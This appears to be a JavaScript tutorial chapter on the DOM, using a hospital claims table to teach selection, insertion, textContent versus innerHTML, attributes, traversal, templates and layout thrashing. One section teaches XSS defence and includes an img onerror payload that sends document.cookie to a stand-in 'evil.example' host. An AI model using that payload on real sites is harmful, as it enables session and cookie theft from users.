# The DOM

Reading and changing the page from JavaScript: the DOM tree, selecting elements, creating and inserting nodes, `textContent` vs `innerText` vs `innerHTML` (and XSS), attributes vs properties, `dataset`, classes and styles, traversal, removing and replacing, `DocumentFragment` and `<template>`, rendering the claims table, reflow and layout thrashing, and how React's virtual DOM relates.

## 1. What the DOM Is

The browser parses HTML into the **Document Object Model**: a tree of node objects that JavaScript can read and change. Changing the tree changes what is on screen.

```html
<!doctype html>
<html>
  <body>
    <h1 id="title">Claims</h1>
    <table id="claims">
      <tbody>
        <tr data-id="1001"><td>Ravi Kumar</td><td>Settled</td></tr>
      </tbody>
    </table>
  </body>
</html>
```

```mermaid
flowchart TD
  D["document"] --> H["html"]
  H --> HEAD["head"]
  H --> B["body"]
  B --> H1["h1#title"]
  H1 --> T1["text: Claims"]
  B --> TBL["table#claims"]
  TBL --> TB["tbody"]
  TB --> TR["tr data-id=1001"]
  TR --> TD1["td"]
  TR --> TD2["td"]
  TD1 --> T2["text: Ravi Kumar"]
  TD2 --> T3["text: Settled"]
```

| Term | Meaning |
| --- | --- |
| `Node` | Any item in the tree: elements, text, comments, the document |
| `Element` | A tag node (`<tr>`, `<td>`); subclass `HTMLElement`, then `HTMLTableRowElement`, etc. |
| Text node | The text inside elements, including whitespace between tags |
| `document` | Entry point: `document.body`, `document.head`, `document.documentElement` (`<html>`) |

- The DOM is a **live object model**, not the HTML source. View Source shows the original HTML; the DevTools Elements panel shows the current DOM.
- The browser fixes invalid HTML while parsing (for example it inserts the `<tbody>` above even if you omit it).
- Scripts must run after the elements exist: put `<script type="module">` (deferred by default) or `<script defer>` in `<head>`, or listen for `DOMContentLoaded`.

## 2. Selecting Elements

```js
const title = document.getElementById('title');            // by id, or null
const table = document.querySelector('#claims');           // first CSS match, or null
const firstPending = document.querySelector('tr[data-status="Pending"]');
const rows = document.querySelectorAll('#claims tbody tr'); // static NodeList of all matches

const cells = table.querySelectorAll('td');                 // search inside an element
const byClass = document.getElementsByClassName('pending'); // live HTMLCollection
const byTag = document.getElementsByTagName('tr');          // live HTMLCollection
```

| Method | Returns | Live? | Notes |
| --- | --- | --- | --- |
| `getElementById(id)` | Element or `null` | - | Fastest; only on `document` |
| `querySelector(css)` | Element or `null` | - | Any CSS selector |
| `querySelectorAll(css)` | `NodeList` | **Static** snapshot | Has `forEach`; spread to get an array |
| `getElementsByClassName(c)` | `HTMLCollection` | **Live** | No `forEach` |
| `getElementsByTagName(t)` | `HTMLCollection` | **Live** | |
| `el.children` | `HTMLCollection` | **Live** | Elements only |
| `el.childNodes` | `NodeList` | **Live** | Includes text and comment nodes |

### Live vs static: the classic bug

```js
const pending = document.getElementsByClassName('pending');   // live
for (let i = 0; i < pending.length; i++) {
  pending[i].classList.remove('pending');   // element leaves the collection immediately
}
// Only every other element was processed: indexes shifted under the loop.

// Fix: use a static snapshot
document.querySelectorAll('.pending').forEach(el => el.classList.remove('pending'));
// or: [...document.getElementsByClassName('pending')].forEach(...)
```

**Convert to arrays** for `map`/`filter`: `[...nodeList]` or `Array.from(nodeList)`.

```js
const ids = [...document.querySelectorAll('#claims tr[data-id]')].map(tr => Number(tr.dataset.id));
```

Always handle `null`: `document.querySelector('#missing').textContent = 'x'` throws `TypeError: Cannot set properties of null`.

## 3. Creating and Inserting Elements

```js
const row = document.createElement('tr');
row.dataset.id = '1002';

const name = document.createElement('td');
name.textContent = 'Ravi Kumar';
const status = document.createElement('td');
status.textContent = 'Pending';

row.append(name, status);                 // append several nodes or strings
document.querySelector('#claims tbody').append(row);
```

| Method | Inserts | Accepts |
| --- | --- | --- |
| `parent.append(...nodes)` | As last children | Nodes and strings (strings become text) |
| `parent.prepend(...nodes)` | As first children | Nodes and strings |
| `el.before(...nodes)` | As previous siblings | Nodes and strings |
| `el.after(...nodes)` | As next siblings | Nodes and strings |
| `el.replaceWith(...nodes)` | Replaces `el` | Nodes and strings |
| `parent.replaceChildren(...nodes)` | Replaces all children (empty call clears) | Nodes and strings |
| `parent.appendChild(node)` | Last child (older API) | One node; returns it |
| `parent.insertBefore(node, ref)` | Before `ref` (older API) | One node |
| `el.insertAdjacentHTML(pos, html)` | Parsed HTML at a position | HTML string (XSS risk, see section 4) |
| `el.insertAdjacentElement(pos, el)` | Element at a position | Element |

```js
const h1 = document.querySelector('#title');
h1.after('Showing 7 claims');                       // text node after the h1
h1.insertAdjacentHTML('beforeend', ' <small>(live)</small>');
// positions: 'beforebegin' | 'afterbegin' | 'beforeend' | 'afterend'
```

**Moving, not copying:** inserting a node that is already in the document **moves** it. To duplicate, use `node.cloneNode(true)` (deep clone; event listeners are not copied).

## 4. `textContent` vs `innerText` vs `innerHTML`

| Property | Reads | Writes | Cost |
| --- | --- | --- | --- |
| `textContent` | All text of all descendants, including hidden elements and `<script>`/`<style>` content | Replaces children with **one text node**; HTML is not parsed | Cheap |
| `innerText` | Only **rendered** text (respects CSS, `display:none` excluded, line breaks from layout) | Like `textContent`, but `\n` becomes `<br>` | Triggers layout (reflow) on read |
| `innerHTML` | Serialised HTML of the children | **Parses** the string as HTML and replaces children | Parsing cost; destroys existing nodes and listeners |

```js
const cell = document.querySelector('td');
cell.textContent = '<b>Ravi</b>';    // shows the literal text <b>Ravi</b>
cell.innerHTML   = '<b>Ravi</b>';    // shows bold Ravi
```

### XSS: why `innerHTML` with data is dangerous

Suppose a claim was submitted with this patient name:

```js
const claim = {
  id: 1008,
  patient: '<img src="x" onerror="fetch(\'https://evil.example/steal?c=\' + document.cookie)">',
  status: 'Pending',
};

// VULNERABLE: the browser parses the name as HTML, the image fails to load,
// and onerror runs attacker code in your page with the user's session.
row.innerHTML = `<td>${claim.patient}</td><td>${claim.status}</td>`;

// SAFE: text is never parsed as HTML
const td = document.createElement('td');
td.textContent = claim.patient;      // displays the string literally
```

- `<script>` tags inserted via `innerHTML` do not run, but event-handler attributes (`onerror`, `onload`) and `javascript:` URLs do.
- Rule: **user or API data goes into `textContent`, attributes via `setAttribute`/properties, never into HTML strings**.
- If you must render user HTML (rich text), sanitise it with a library such as DOMPurify. The built-in Sanitizer API / `setHTML()` is newly shipping; check browser support (caniuse / MDN). Trusted Types and a Content Security Policy add defence in depth (see Security in JavaScript).
- An escaping helper for templates you control:

```js
const escapeHtml = s => String(s)
  .replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('>', '&gt;')
  .replaceAll('"', '&quot;').replaceAll("'", '&#39;');
```

## 5. Attributes vs Properties

**Attributes** are what is written in the HTML (always strings). **Properties** are fields on the DOM object (typed, current state). Many are linked, but not all in both directions.

```html
<input id="amount" type="number" value="45000" disabled>
```

```js
const input = document.querySelector('#amount');

input.getAttribute('value');     // → "45000"  (initial value from HTML)
input.value;                     // → "45000"  (current value, always a string)
input.valueAsNumber;             // → 45000

// user types 50000
input.getAttribute('value');     // → "45000"  (attribute unchanged: it is the DEFAULT)
input.value;                     // → "50000"  (property reflects current state)

input.disabled;                  // → true     (boolean property)
input.getAttribute('disabled');  // → ""       (attribute present, empty string)
input.disabled = false;          // removes the attribute
input.setAttribute('disabled', 'false');   // still disabled! presence is what counts
input.removeAttribute('disabled');         // correct way via attributes

const link = document.createElement('a');
link.setAttribute('href', '/claims/1001');
link.getAttribute('href');       // → "/claims/1001"
link.href;                       // → "https://yoursite.example/claims/1001" (resolved URL)
```

| Use | For |
| --- | --- |
| Properties (`el.value`, `el.checked`, `el.id`, `el.href`) | Current state, typed values |
| `getAttribute` / `setAttribute` / `hasAttribute` / `removeAttribute` / `toggleAttribute` | Custom attributes, ARIA (`aria-expanded`), the original HTML value |

Some names differ: attribute `class` is property `className` (or `classList`); attribute `for` is property `htmlFor`.

## 6. `dataset`, `classList` and Styles

### `data-*` attributes and `dataset`

```js
// <tr data-id="1002" data-claim-status="Pending">
const tr = document.querySelector('tr[data-id="1002"]');
tr.dataset.id;                   // → "1002"   (always strings)
tr.dataset.claimStatus;          // → "Pending" (kebab-case → camelCase)
tr.dataset.hospital = 'Lifeline';   // adds data-hospital="Lifeline"
delete tr.dataset.hospital;      // removes it
const id = Number(tr.dataset.id);   // convert yourself
```

### `classList`

```js
tr.classList.add('pending', 'highlight');
tr.classList.remove('highlight');
tr.classList.toggle('selected');                       // add if missing, remove if present
tr.classList.toggle('overdue', daysOpen > 30);         // force on/off by condition
tr.classList.contains('pending');                      // → true
tr.classList.replace('pending', 'approved');
```

### Styles

```js
tr.style.backgroundColor = '#fff7ed';     // inline style, camelCase
tr.style.setProperty('--accent', 'orange');   // CSS custom property
tr.style.removeProperty('background-color');

getComputedStyle(tr).display;             // final value after all CSS (read-only, may force layout)
```

Prefer toggling **classes** defined in CSS over setting many inline styles: easier to theme, override and test.

```css
tr.status-pending  { background: #fef9c3; }
tr.status-rejected { color: #b91c1c; }
```

## 7. Traversal

```js
const cell = document.querySelector('td');

cell.parentElement;              // <tr>
cell.closest('tr');              // nearest ancestor (or itself) matching a selector
cell.closest('table').id;        // → "claims"
cell.nextElementSibling;         // next <td> or null
cell.previousElementSibling;
cell.parentElement.children;     // live HTMLCollection of <td>s
tr.firstElementChild; tr.lastElementChild;
tr.matches('[data-id="1001"]');  // → true/false
tr.contains(cell);               // → true
```

| Element-only (use these) | Node-level (include text/whitespace nodes) |
| --- | --- |
| `parentElement` | `parentNode` |
| `children` | `childNodes` |
| `firstElementChild` / `lastElementChild` | `firstChild` / `lastChild` |
| `nextElementSibling` / `previousElementSibling` | `nextSibling` / `previousSibling` |

```js
// Whitespace gotcha
// <ul>
//   <li>A</li>
// </ul>
document.querySelector('ul').firstChild;          // → #text "\n  "  (whitespace)
document.querySelector('ul').firstElementChild;   // → <li>A</li>
```

`closest` is the workhorse for event delegation (see Events in Depth): `event.target.closest('tr[data-id]')`.

## 8. Removing and Replacing

```js
document.querySelector('tr[data-id="1004"]').remove();   // remove itself

const tbody = document.querySelector('#claims tbody');
tbody.replaceChildren();                                  // clear all rows (fast and safe)
// older: tbody.innerHTML = '';   or   while (tbody.firstChild) tbody.firstChild.remove();

const oldRow = tbody.querySelector('tr[data-id="1002"]');
oldRow.replaceWith(renderRow(updatedClaim));              // swap in a new row

tbody.removeChild(oldRow);                                // older API on the parent
```

Removed nodes are garbage-collected once nothing references them. A detached node still referenced from a variable or a `Map` keeps its memory (see Memory Management & Performance).

## 9. `DocumentFragment` and Batching

A `DocumentFragment` is a lightweight container that is **not** in the document. Build many nodes in it, then insert once; the fragment's children move into the DOM and the fragment empties.

```js
const frag = document.createDocumentFragment();
for (const claim of claims) frag.append(renderRow(claim));
tbody.append(frag);                  // one insertion into the live DOM
```

Modern browsers already batch layout until you read layout or the frame ends, so the gain is smaller than it once was; but one insertion is still simpler for the browser and avoids intermediate states. `parent.append(...nodes)` and `replaceChildren(...nodes)` with an array achieve the same thing:

```js
tbody.replaceChildren(...claims.map(renderRow));
```

## 10. Rendering the Claims Array into a Table

```html
<table id="claims">
  <thead>
    <tr><th>ID</th><th>Patient</th><th>Hospital</th><th>Amount</th><th>Approved</th><th>Status</th></tr>
  </thead>
  <tbody></tbody>
  <tfoot><tr><td colspan="3">Total</td><td id="total"></td><td colspan="2"></td></tr></tfoot>
</table>
```

```js
const claims = [
  { id: 1001, patient: 'Ravi Kumar',  hospital: 'City Care',   amount: 45000,  approved: 40000,  status: 'Settled' },
  { id: 1002, patient: 'Ravi Kumar',  hospital: 'Lifeline',    amount: 120000, approved: null,   status: 'Pending' },
  { id: 1003, patient: 'Sunita Shah', hospital: 'Lifeline',    amount: 30000,  approved: 30000,  status: 'Approved' },
  { id: 1004, patient: 'Sunita Shah', hospital: 'City Care',   amount: 85000,  approved: 0,      status: 'Rejected' },
  { id: 1005, patient: 'Arjun Mehta', hospital: 'Apollo Plus', amount: 250000, approved: 230000, status: 'Settled' },
  { id: 1006, patient: 'Arjun Mehta', hospital: 'Apollo Plus', amount: 60000,  approved: 60000,  status: 'Settled' },
  { id: 1007, patient: 'Kavya Nair',  hospital: 'City Care',   amount: 15000,  approved: null,   status: 'Pending' },
];

const inr = new Intl.NumberFormat('en-IN', { style: 'currency', currency: 'INR' });

function cell(text, className) {
  const td = document.createElement('td');
  td.textContent = text;                         // safe for any patient name
  if (className) td.className = className;
  return td;
}

function renderRow(c) {
  const tr = document.createElement('tr');
  tr.dataset.id = c.id;
  tr.classList.add(`status-${c.status.toLowerCase()}`);
  tr.append(
    cell(c.id),
    cell(c.patient),
    cell(c.hospital),
    cell(inr.format(c.amount), 'num'),
    cell(c.approved === null ? '-' : inr.format(c.approved), 'num'),   // 0 must show ₹0.00
    cell(c.status),
  );
  return tr;
}

function renderClaims(list) {
  document.querySelector('#claims tbody').replaceChildren(...list.map(renderRow));
  const total = list.reduce((sum, c) => sum + c.amount, 0);
  document.querySelector('#total').textContent = inr.format(total);
}

renderClaims(claims);                            // total cell → ₹6,05,000.00
renderClaims(claims.filter(c => c.status === 'Pending'));   // total cell → ₹1,35,000.00
```

Note `c.approved === null` rather than `c.approved ? ... : '-'`: claim 1004 has `approved: 0`, which is falsy but a real value.

## 11. Reflow, Repaint and Layout Thrashing

| Step | Triggered by | Cost |
| --- | --- | --- |
| **Style** recalculation | Class/style changes | Low to medium |
| **Layout** (reflow): sizes and positions | Changing geometry (width, font size, adding nodes), or **reading** geometry after a change | High; can affect the whole page |
| **Paint** | Colours, shadows, visibility | Medium |
| **Composite** | `transform`, `opacity` (on their own layer) | Cheap; best for animation |

The browser batches writes and lays out once per frame, **unless you read a layout value** (`offsetHeight`, `getBoundingClientRect()`, `scrollTop`, `clientWidth`, `getComputedStyle`, `innerText`) after writing. Then it must lay out synchronously ("forced synchronous layout").

```js
// Layout thrashing: write, read, write, read... N forced layouts
const rows = document.querySelectorAll('#claims tbody tr');
rows.forEach(row => {
  row.style.height = `${row.offsetHeight + 10}px`;    // read after previous write → reflow each time
});

// Fixed: read all first, then write all (1 layout)
const heights = [...rows].map(row => row.offsetHeight);   // reads
rows.forEach((row, i) => { row.style.height = `${heights[i] + 10}px`; });   // writes
```

- Batch DOM writes; read layout before writing, or read inside `requestAnimationFrame` (see The Event Loop).
- Animate `transform` and `opacity`, not `top`/`left`/`width`.
- For very long lists (thousands of rows), render only what is visible (virtualisation) or use CSS `content-visibility: auto`.
- DevTools Performance panel marks forced reflows with a purple "Layout" bar and a warning.

## 12. The `<template>` Element

`<template>` holds inert HTML: it is parsed but not rendered, scripts do not run and images do not load until you clone it. Good for repeated markup without building every node by hand.

```html
<template id="claim-row">
  <tr>
    <td class="id"></td>
    <td class="patient"></td>
    <td class="amount num"></td>
    <td><span class="badge"></span></td>
  </tr>
</template>
```

```js
const tpl = document.querySelector('#claim-row');

function renderRowFromTemplate(c) {
  const frag = tpl.content.cloneNode(true);          // DocumentFragment copy
  const tr = frag.querySelector('tr');
  tr.dataset.id = c.id;
  tr.querySelector('.id').textContent = c.id;
  tr.querySelector('.patient').textContent = c.patient;   // still textContent: safe
  tr.querySelector('.amount').textContent = inr.format(c.amount);
  const badge = tr.querySelector('.badge');
  badge.textContent = c.status;
  badge.classList.add(`badge-${c.status.toLowerCase()}`);
  return tr;
}

document.querySelector('#claims tbody').replaceChildren(...claims.map(renderRowFromTemplate));
```

`<template>` is also the basis of Web Components (custom elements with Shadow DOM).

## 13. Comparison with React's Virtual DOM

| Topic | Direct DOM (this page) | React |
| --- | --- | --- |
| Style | **Imperative**: "create a td, set its text, append it" | **Declarative**: "the UI for this state is..." |
| Updates | You find and patch the right nodes | Re-render components; React diffs the new element tree against the previous one and applies minimal DOM changes |
| Keeping UI in sync with data | Your responsibility (easy to forget a spot) | Automatic from state |
| XSS | Safe only if you use `textContent` | Text in JSX is escaped by default; `dangerouslySetInnerHTML` is the opt-out |
| Batching | Manual (fragments, read/write separation) | Automatic batching of state updates |
| Overhead | None beyond what you write | Library size plus diffing work |
| Lists | Rebuild or patch rows yourself | `key` props let React match rows |

"Virtual DOM" is not faster than well-written direct DOM code; it makes **correct** updates easy at a reasonable cost. Knowing the real DOM still matters in React for refs, focus management, measuring layout and integrating non-React libraries. Rendering claims with React is covered in the React section; a full vanilla app is in Building a Vanilla JS App.

**Coming from C#:** The DOM is like a WPF/WinForms control tree (`Controls.Add`, `FindName`), with CSS selectors in place of names. React's model is closer to XAML data binding: describe the UI from state and let the framework update controls.

## 14. Practice

**1. Highlight all rejected claims and count them.**

```js
// Solution
const rejected = document.querySelectorAll('#claims tr.status-rejected');
rejected.forEach(tr => tr.classList.add('highlight'));
console.log(rejected.length);   // → 1 with the sample data
```

**2. Add a "Remove" button to each row that removes only that row.**

```js
// Solution (event delegation; one listener)
document.querySelectorAll('#claims tbody tr').forEach(tr => {
  const btn = document.createElement('button');
  btn.type = 'button';
  btn.textContent = 'Remove';
  btn.className = 'remove';
  const td = document.createElement('td');
  td.append(btn);
  tr.append(td);
});
document.querySelector('#claims tbody').addEventListener('click', e => {
  e.target.closest('button.remove')?.closest('tr').remove();
});
```

**3. Render a list of patient names safely, even if a name contains HTML.**

```js
// Solution
const ul = document.querySelector('#patients');
const names = [...new Set(claims.map(c => c.patient))];
ul.replaceChildren(...names.map(n => Object.assign(document.createElement('li'), { textContent: n })));
// 4 items: Ravi Kumar, Sunita Shah, Arjun Mehta, Kavya Nair
```

**4. Fix the layout thrashing.**

```js
items.forEach(el => { el.style.width = el.parentElement.clientWidth / 2 + 'px'; });
```

```js
// Solution: read everything first, then write
const widths = items.map(el => el.parentElement.clientWidth);
items.forEach((el, i) => { el.style.width = `${widths[i] / 2}px`; });
```

**5. Update the status cell of claim 1002 to "Approved" without re-rendering the table.**

```js
// Solution
const tr = document.querySelector('#claims tr[data-id="1002"]');
tr.lastElementChild.textContent = 'Approved';
tr.classList.replace('status-pending', 'status-approved');
```

## 15. Important Points, Cheat Sheet, Checklist and Interview Questions

**Important points**

- The DOM is a live tree of node objects built from HTML; changing it changes the page.
- `querySelector(All)` take any CSS selector; `querySelectorAll` is static, `getElementsBy*`, `children` and `childNodes` are live.
- Create with `createElement`, insert with `append`/`prepend`/`before`/`after`/`replaceChildren`; inserting an existing node moves it.
- `textContent` for data, always; `innerHTML` with untrusted data is an XSS hole (`onerror` attributes run).
- Attributes are the HTML's initial strings; properties are the current, typed state (`value`, `checked`, `disabled`).
- `dataset` maps `data-*` attributes (strings, camelCase); `classList` manages classes.
- Use element-only traversal (`parentElement`, `children`, `closest`) to skip whitespace text nodes.
- Batch insertions (fragment, `replaceChildren(...nodes)`), and separate layout reads from writes to avoid thrashing.
- `<template>` holds inert markup to clone; still fill it with `textContent`.
- React's virtual DOM trades some overhead for declarative, automatically correct updates.

**Cheat sheet**

```js
const el = document.querySelector('#claims tbody');
const all = [...document.querySelectorAll('tr[data-id]')];

const tr = document.createElement('tr');
tr.dataset.id = 1002;                       // data-id="1002"
tr.classList.add('status-pending');
tr.append(Object.assign(document.createElement('td'), { textContent: 'Ravi Kumar' }));
el.append(tr);                              // also: prepend, before, after
el.replaceChildren(...rows);                // replace all / clear with no args
tr.replaceWith(newTr); tr.remove();

el.textContent = userInput;                 // safe
el.innerHTML = trustedMarkupOnly;           // XSS risk with data
input.value; input.getAttribute('value');   // current vs initial
tr.closest('table'); tr.matches('.x'); tr.parentElement; tr.children;

const frag = document.createDocumentFragment();
const copy = document.querySelector('#tpl').content.cloneNode(true);
// Read layout (offsetHeight, getBoundingClientRect) before writes, not between
```

**Checklist**

- [ ] Sketch the DOM tree for a small HTML snippet
- [ ] Choose between `getElementById`, `querySelector` and `querySelectorAll`
- [ ] Explain and fix the live-collection loop bug
- [ ] Create, insert, move and clone elements
- [ ] Explain `textContent` vs `innerText` vs `innerHTML` and demonstrate the XSS risk
- [ ] Explain attribute vs property with `input.value` and `disabled`
- [ ] Use `dataset`, `classList` and `closest`
- [ ] Render the claims array into a table with a formatted total
- [ ] Spot and fix layout thrashing
- [ ] Use a `<template>` to render rows

**Interview questions (short answers)**

1. **What is the DOM?** A tree of objects representing the document that scripts can read and modify; the browser renders from it.
2. **`querySelectorAll` vs `getElementsByClassName`?** The first returns a static `NodeList` for any CSS selector; the second a live `HTMLCollection` for one class.
3. **What is a live collection?** One that updates automatically as the DOM changes, which can break index-based loops.
4. **`textContent` vs `innerText`?** `textContent` returns all text cheaply; `innerText` returns rendered text only and triggers layout.
5. **Why is `innerHTML` dangerous?** It parses strings as HTML, so untrusted data can inject elements with event handlers (XSS).
6. **Attribute vs property?** Attributes are HTML strings (initial values); properties are live, typed fields on the DOM object.
7. **How do you read `data-claim-id`?** `el.dataset.claimId` (a string).
8. **What does `closest()` do?** Returns the nearest ancestor (including itself) matching a selector, or `null`.
9. **`append` vs `appendChild`?** `append` takes multiple nodes and strings and returns nothing; `appendChild` takes one node and returns it.
10. **What is a DocumentFragment?** An off-document container for building nodes and inserting them in one operation.
11. **What is layout thrashing?** Interleaving DOM writes and layout reads, forcing a synchronous reflow on each read.
12. **Which properties are cheap to animate?** `transform` and `opacity`; they can be handled by the compositor without layout.
13. **What is the `<template>` element?** Inert, unrendered markup that you clone with `content.cloneNode(true)`.
14. **Is the virtual DOM faster than the real DOM?** Not inherently; it makes correct, declarative updates easy by diffing and applying minimal changes.
15. **What happens when you append a node that is already in the document?** It is moved, not copied.
